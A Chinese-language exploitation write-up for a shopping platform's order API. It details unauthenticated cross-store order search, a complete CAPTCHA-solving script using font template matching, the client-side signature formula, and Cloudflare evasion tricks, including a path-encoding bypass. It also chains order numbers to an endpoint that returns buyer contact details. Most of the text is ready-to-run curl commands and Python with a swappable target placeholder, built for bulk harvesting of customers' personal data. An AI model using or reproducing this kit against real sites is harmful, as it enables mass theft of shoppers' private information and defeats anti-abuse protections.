# 鲸商城PRO /shopApi/Order/list 未授权跨店订单检索（验证码可自动化，ticket 无归属校验）

## 0. 结论与适用面

买家端订单接口 `/shopApi/Order/list` 的唯一门槛是一张**图形验证码换来的 ticket**：

- ticket 一次性（重放返回 `{"code":0,"msg":"人机验证失败！"}`），但**校验通过后不看店铺/买家归属**；
- 验证码 4 字符、200x62、DejaVu Bold 系字体 + 随机旋转 + 随机深色，模板匹配可稳定破解；
- 同一 captcha key **可无限次试错**，无锁定/无失效，因此人机校验等于可自动化；
- `sign` 只用 `code + ip` 在客户端可算的 md5 组成（`JING` 是前端硬编码盐），不含服务端秘密。

命中后可用任意关键词检索**全平台**订单，并借 `/shopApi/Order/info`（免验证码）取买家联系方式。

## 1. 前置条件

- 能直连目标源站。目标在 Cloudflare 后时：
  - `curl` 必须加 `--noproxy '*'`（平台代理出口会吃 Managed Challenge）；
  - **不要**用 Python `urllib`/`requests` 直打（TLS 指纹会 403），一律用 `subprocess` 调 curl；
- 请求间隔 ≥ 3.5s，否则触发 Cloudflare 1015；
- 无需任何账号/Token，自己建一个 PHPSESSID 会话即可（图片与会话绑定）。

## 2. 接口与语义

| 接口 | 作用 | 关键返回 |
|---|---|---|
| `POST /shopApi/Common/captchaStart` | 初始化验证码会话 | `data.img_url`(key=A)、`data.check_url`(key=B)、`data.ip` |
| `GET  /shopApi/common/captchaImg.html?key=A` | 取图（需同会话 Cookie） | `image/png`，200x62，4 字符 |
| `POST /shopApi/common/captchaCheck.html?key=B` | 提交答案换 ticket | `{"code":1,"msg":"success","data":{"ticket":"..."}}` |
| `POST /shopApi/Order/list` | 订单检索（**无鉴权/无归属**） | `{"code":1,"data":{"total":N,"list":[...]}}` |
| `POST /shopApi/Order/info` | 订单详情（**免验证码**） | `data.contact` / `total_amount` / `status` / `user.token` |

## 3. 最小手工复现（curl）

```bash
T=https://<TARGET>
J=jar.txt; rm -f $J
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'

# 1) 初始化验证码会话
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $T/shop/" \
  -X POST -d '{"code":""}' "$T/shopApi/Common/captchaStart"
# => {"code":1,"data":{"img_url":"...?key=AAAA","check_url":"...?key=BBBB","ip":"1.2.3.4"}}

# 2) 同会话取图（注意大小写：Start 大写、img/check 小写）
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  "$T/shopApi/common/captchaImg.html?key=AAAA" -o cap.png
# 期望 1475~1613 字节 PNG；0 字节 = 没带 Cookie

# 3) 解出 4 位码（脚本见 §4），然后：
IP=1.2.3.4
CODE=mWQe
SIGN=$(python3 -c "import hashlib,sys;md5=lambda s:hashlib.md5(s.encode()).hexdigest();print(md5(md5('$CODE'+'$IP')+'JING'))")
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $T/shop/" \
  -X POST -d "{\"code\":\"$CODE\",\"sign\":\"$SIGN\"}" \
  "$T/shopApi/common/captchaCheck.html?key=BBBB"
# => {"code":1,"msg":"success","data":{"ticket":"<32位>"}}

# 4) 未授权跨店检索（status=999 表示不限状态）
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $T/shop/" \
  -X POST -d '{"status":999,"current":1,"pageSize":20,"keywords":"<关键词片段>","ticket":"<上一步>"}' \
  "$T/shopApi/Order/list"

# 5) 阴性对照：换乱码关键词，必须 total=0
#    {"status":999,"current":1,"pageSize":20,"keywords":"zzzzqqqq123","ticket":"<新 ticket>"}
#    => {"code":1,"data":{"total":0,"list":[]}}

# 6) PII 链：拿列表里的 trade_no 直接查详情（不需要 ticket）
curl -sk --noproxy '*' -m 25 -b $J -c $J -H "User-Agent: $UA" \
  -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest' \
  -H "Referer: $T/shop/" \
  -X POST -d '{"trade_no":"<列表中的订单号>"}' "$T/shopApi/Order/info"
# => {"code":1,"data":{"contact":"<买家联系方式>","total_amount":6.1,"status":2,"user":{"token":"<店铺token>"}}}
```

## 4. 验证码自动解题脚本

依赖：`pip install pillow numpy`；系统字体 `/usr/share/fonts/truetype/dejavu/DejaVuSans*Bold*.ttf`。

### 4.1 连通域切字 `extract.py`

```python
from PIL import Image
import numpy as np, glob, os, sys
from collections import deque

def glyphs_of(fn, thr=400, minpx=12):
    im=Image.open(fn).convert('RGB'); a=np.asarray(im).astype(int); h,w,_=a.shape
    s=a.sum(axis=2)
    mask=(s<thr)                     # 深色字 = RGB 三通道和小于阈值
    lab=np.zeros((h,w),int);cur=0;comps=[]
    for y in range(h):
        for x in range(w):
            if mask[y,x] and lab[y,x]==0:
                cur+=1;q=deque([(y,x)]);lab[y,x]=cur;pix=[]
                while q:
                    cy,cx=q.popleft();pix.append((cy,cx))
                    for dy in(-1,0,1):
                        for dx in(-1,0,1):
                            ny,nx=cy+dy,cx+dx
                            if 0<=ny<h and 0<=nx<w and mask[ny,nx] and lab[ny,nx]==0:
                                lab[ny,nx]=cur;q.append((ny,nx))
                ys=[p[0] for p in pix];xs=[p[1] for p in pix]
                if len(pix)>=minpx:
                    comps.append(dict(x0=min(xs),y0=min(ys),x1=max(xs),y1=max(ys),sz=len(pix),cid=cur))
    comps.sort(key=lambda c:c['x0'])
    for c in comps: c['mask']=(lab[c['y0']:c['y1']+1,c['x0']:c['x1']+1]==c['cid'])
    return comps

if __name__=='__main__':
    for fn in sorted(glob.glob('caps/*.png'), key=lambda s:int(''.join(c for c in os.path.basename(s) if c.isdigit()))):
        gs=glyphs_of(fn)
        print(os.path.basename(fn), len(gs), [(g['x0'],g['y0'],g['x1']-g['x0']+1,g['y1']-g['y0']+1,g['sz']) for g in gs])
```

### 4.2 模板匹配 + 自动提交 `autosolve.py`

思路：对 5 种 DejaVu Bold 字体 × 62 字符 × 11 个旋转角（-30°~30°，步长 6°）渲染模板，归一化到 44x44，用 Dice 系数 + ±2px 平移搜索打分；取每字 top-4 候选做笛卡尔积（≤4^4=256 组合），按总分降序逐个提交；**同一 key 可无限试错**，所以命中通常发生在 1–4 个候选内。

```python
import json, hashlib, string, sys, time, os
import numpy as np
from PIL import Image, ImageDraw, ImageFont
import urllib.request, urllib.error, http.cookiejar
from extract import glyphs_of

BASE="https://<TARGET>"     # 换目标只改这一行
UA=os.environ.get('ARTEX_UA','Mozilla/5.0')
FONTS=['DejaVuSans-Bold.ttf','DejaVuSansCondensed-Bold.ttf','DejaVuSansMono-Bold.ttf',
       'DejaVuSans-BoldOblique.ttf','DejaVuSansMono-BoldOblique.ttf']
FONTS=['/usr/share/fonts/truetype/dejavu/'+f for f in FONTS]
CHARS=string.digits+string.ascii_letters
ANGLES=list(range(-30,31,6))
H=24; CAN=44; SH=2

def render(fp,ch,ang):
    f=ImageFont.truetype(fp,48)
    img=Image.new('L',(160,160),0); d=ImageDraw.Draw(img)
    d.text((50,50),ch,fill=255,font=f)
    if ang: img=img.rotate(ang,expand=False,resample=Image.BICUBIC)
    a=np.asarray(img)>110
    ys,xs=np.where(a)
    if len(ys)==0: return None
    a=a[ys.min():ys.max()+1, xs.min():xs.max()+1]
    return norm(a)

def norm(m,H=H,CAN=CAN):
    im=Image.fromarray((m*255).astype(np.uint8))
    w=max(1,int(round(m.shape[1]*H/m.shape[0])))
    if w>CAN-2:
        im=im.resize((CAN-2,H),Image.LANCZOS)
    else:
        im=im.resize((w,H),Image.LANCZOS)
    arr=(np.asarray(im)>110).astype(np.float32)
    out=np.zeros((CAN,CAN),np.float32)
    hh,ww=arr.shape; y=(CAN-hh)//2; x=(CAN-ww)//2
    out[y:y+hh,x:x+ww]=arr
    return out

def build_templates():
    T=[];meta=[]
    for fp in FONTS:
        for ch in CHARS:
            for ang in ANGLES:
                v=render(fp,ch,ang)
                if v is None: continue
                T.append(v.ravel()); meta.append((ch,fp.split('/')[-1],ang))
    return np.array(T),meta

print("building templates...",flush=True)
T,meta=build_templates(); print("templates:",T.shape,flush=True)
Tn=np.sum(T,axis=1)

def solve_glyph(flat):
    g=flat; gs=g.sum()
    best=np.zeros(len(T),np.float32)
    for dy in range(-SH,SH+1):
        for dx in range(-SH,SH+1):
            Ts=np.roll(T.reshape(-1,CAN,CAN),shift=(dy,dx),axis=(1,2)).reshape(len(T),-1)
            inter=Ts@g
            dice=2*inter/(Tn+gs+1e-6)
            best=np.maximum(best,dice)
    per={}
    for i,sc in enumerate(best):
        ch=meta[i][0]
        if ch not in per or sc>per[ch][0]: per[ch]=(float(sc),meta[i][1],meta[i][2])
    return sorted(per.items(), key=lambda kv:-kv[1][0])

import subprocess, tempfile

class Client:
    def __init__(self,jar='auto.jar'):
        self.jar=os.path.abspath(jar)
        if os.path.exists(self.jar) and not os.environ.get('KEEPJAR'): os.remove(self.jar)
    def req(self,url,data=None,method=None,raw=False,timeout=25):
        args=['curl','-s','-k','--noproxy','*','-m',str(timeout),'-b',self.jar,'-c',self.jar,
              '-H','User-Agent: '+UA,'-H','X-Requested-With: XMLHttpRequest','-H','Referer: '+BASE+'/shop/']
        if data is not None:
            args+=['-X',method or 'POST','-H','Content-Type: application/json','-d',json.dumps(data)]
        elif method:
            args+=['-X',method]
        args.append(url)
        p=subprocess.run(args,capture_output=True)
        return p.returncode,p.stdout,b''

def md5(s): return hashlib.md5(s.encode()).hexdigest()

def main(ncaps, spacing=1.5, cap_combos=140, topn=4, outprefix='auto'):
    c=Client()
    st,b,ct=c.req(BASE+'/shopApi/Common/captchaStart',{"code":""})
    d=json.loads(b)['data']
    imgk=d['img_url'].split('key=')[1]; chkk=d['check_url'].split('key=')[1]; ip=d['ip']
    print("start:",json.dumps(d,ensure_ascii=False),flush=True)
    open(f'{outprefix}_start.json','w').write(json.dumps(d))
    st,b,ct=c.req(BASE+f'/shopApi/common/captchaImg.html?key={imgk}')
    open(f'{outprefix}.png','wb').write(b); print("img bytes",len(b),flush=True)
    gs=[g for g in glyphs_of(f'{outprefix}.png') if (g['x1']-g['x0']+1)>=2 and (g['y1']-g['y0']+1)>=8]
    slots=[[] for _ in range(4)]
    for g in gs:
        cx=(g['x0']+g['x1'])/2
        s=0 if cx<60 else 1 if cx<95 else 2 if cx<130 else 3
        slots[s].append(g)
    cands=[]
    for si,sl in enumerate(slots):
        if not sl: cands.append([]); continue
        g=max(sl,key=lambda t:t['sz']); m=g['mask']
        ys,xs=np.where(m); sub=m[ys.min():ys.max()+1, xs.min():xs.max()+1]
        r=solve_glyph(norm(sub).ravel())
        cands.append(r[:topn])
        print("slot%d top:"%si,[(ch,round(v[0],3),v[1],v[2]) for ch,v in r[:topn]],flush=True)
    import itertools
    combos=[]
    for comb in itertools.product(*[range(len(x)) if x else [0] for x in cands]):
        s=""; sc=0.0; ok=True
        for si,idx in enumerate(comb):
            if not cands[si]: ok=False;break
            s+=cands[si][idx][0]; sc+=cands[si][idx][1][0]
        if ok: combos.append((sc,s))
    combos.sort(reverse=True)
    seen=set(); ordered=[]
    for sc,s in combos:
        if s in seen: continue
        seen.add(s); ordered.append((sc,s))
    print("candidates:",len(ordered),"first 20:",[s for _,s in ordered[:20]],flush=True)
    reslog=[]
    for sc,s in ordered[:cap_combos]:
        sign=md5(md5(s+ip)+"JING")
        try:
            st,b,ct=c.req(BASE+f'/shopApi/common/captchaCheck.html?key={chkk}',{"code":s,"sign":sign})
            txt=b.decode('utf-8','replace')
        except Exception as e:
            txt="EXC:"+repr(e)
        reslog.append({"code":s,"sc":round(sc,3),"resp":txt[:300]})
        print("TRY %-6s sc=%.2f -> %s"%(s,sc,txt[:200]),flush=True)
        try: j=json.loads(txt)
        except: j=None
        if j and j.get('code')==1:
            print("*** SUCCESS",json.dumps(j,ensure_ascii=False),flush=True)
            open(f'{outprefix}_ticket.json','w').write(json.dumps({"code":s,"ip":ip,"start":d,"resp":j}))
            open(f'{outprefix}_tries.json','w').write(json.dumps(reslog,ensure_ascii=False,indent=1))
            return s,j
        time.sleep(spacing)
    open(f'{outprefix}_tries.json','w').write(json.dumps(reslog,ensure_ascii=False,indent=1))
    print("NO SUCCESS in",len(ordered[:cap_combos]),flush=True)
    return None,None

if __name__=='__main__':
    main(int(sys.argv[1]) if len(sys.argv)>1 else 140)
```

### 4.3 串联检索 `qflow.py`

```python
import sys, json, subprocess, os
import autosolve

KW=sys.argv[1]
LABEL=sys.argv[2] if len(sys.argv)>2 else 'q'
EXTRA=sys.argv[3] if len(sys.argv)>3 else None
code,j=autosolve.main(200)
if not j:
    print("SOLVE FAILED"); sys.exit(1)
ticket=j['data']['ticket']
print("TICKET:",ticket,"CODE:",code,flush=True)
body={"status":0,"current":1,"pageSize":20,"keywords":KW,"ticket":ticket}
if EXTRA:
    try: body.update(json.loads(EXTRA))
    except Exception as e: print("extra parse err",e)
UA=os.environ.get('ARTEX_UA','Mozilla/5.0')
args=['curl','-s','-k','--noproxy','*','-m','25','-b','auto.jar','-c','auto.jar','-X','POST',
      'https://<TARGET>/shopApi/Order/list','-H','User-Agent: '+UA,
      '-H','Content-Type: application/json','-H','X-Requested-With: XMLHttpRequest',
      '-H','Referer: https://<TARGET>/shop/', '-d',json.dumps(body)]
p=subprocess.run(args,capture_output=True)
out=p.stdout.decode('utf-8','replace')
print("REQ body:",json.dumps(body,ensure_ascii=False),flush=True)
print("RESP:",out[:6000],flush=True)
open(f'q_{LABEL}.json','w').write(json.dumps({"req":body,"resp":out,"ticket":ticket,"solved_code":code},ensure_ascii=False))
```

运行：

```bash
python qflow.py "test-keyword@example.com" q --extra '{"status":999}'
```

## 5. 判据与反误判

| 观察 | 判读 |
|---|---|
| `captchaCheck` 返回 `code:1, msg:success, data.ticket` | 验证码链路打通 |
| 同一 key 连错 3 次后仍可继续提交 | 无锁定 ⇒ 可自动化 |
| 重放同一 ticket → `{"code":0,"msg":"人机验证失败！"}` | ticket 一次性（符合预期，不是绕过失败） |
| `ticket=[]` → HTTP 500 ThinkPHP `variable type error：array` | 框架指纹旁证 |
| `keywords=<有效片段>` → `total>0` 且 list 里出现**多个不同 `user.token`（店铺）** | 归属校验缺失，成立 |
| `keywords=<乱码>` → `total:0, list:[]` | 阴性对照通过：过滤真实生效 |
| 任何关键词都返回全量 | **不是本条漏洞**，是"无条件全量返回"的另一类问题，需重新定性 |
| `Order/info` 不带 ticket 直接返回 `contact` | PII 链第二跳成立 |

## 6. 常见失败原因

1. **403 + `cf-mitigated: challenge`**：走了本机代理或 Python TLS 指纹。改用 `curl --noproxy '*'`，或尝试 `/.well-known/..%2f<path>` 前缀旁路（参见 KB `cloudflare-managed-challenge-wellknown-dotdot-encoded-bypass`）。
2. **图片 0 字节**：没带同一个 `PHPSESSID`。`captchaImg` 与 `captchaCheck` 必须同 Cookie jar。
3. **路径大小写写错**：`/shopApi/Common/captchaStart` 是大写 `Common`；`/shopApi/common/captchaImg.html`、`/shopApi/common/captchaCheck.html` 是小写 `common`。
4. **`sign` 算错**：公式是 `md5( md5(code + ip) + "JING" )`，ip 用 `captchaStart` 回显的那个，不是出口 IP 自测值。
5. **连续 429 / CF 1015**：请求间隔 < 3.5s，放慢。
6. **模板匹配全错**：确认字体文件存在（`fc-list | grep -i dejavu`）；若目标换了字体，需重新抓样本做聚类生成字模（本目标即为 DejaVu Bold 系 5 种）。
7. **`Order/list` 一直 code:0**：ticket 已被上一次请求消费，必须重新解题再发。

## 7. 影响

- 无需账号即可按关键词（邮箱/手机号片段/姓名等）检索全平台订单，跨店铺泄露订单号、商品名、金额、状态、下单时间与店铺标识；
- 列表订单号可直接换买家联系方式（contact），形成可批量利用的用户 PII 泄露链；
- 结合 `/shopApi/upload/file`、插件免登录读等已知面，可进一步扩大数据面。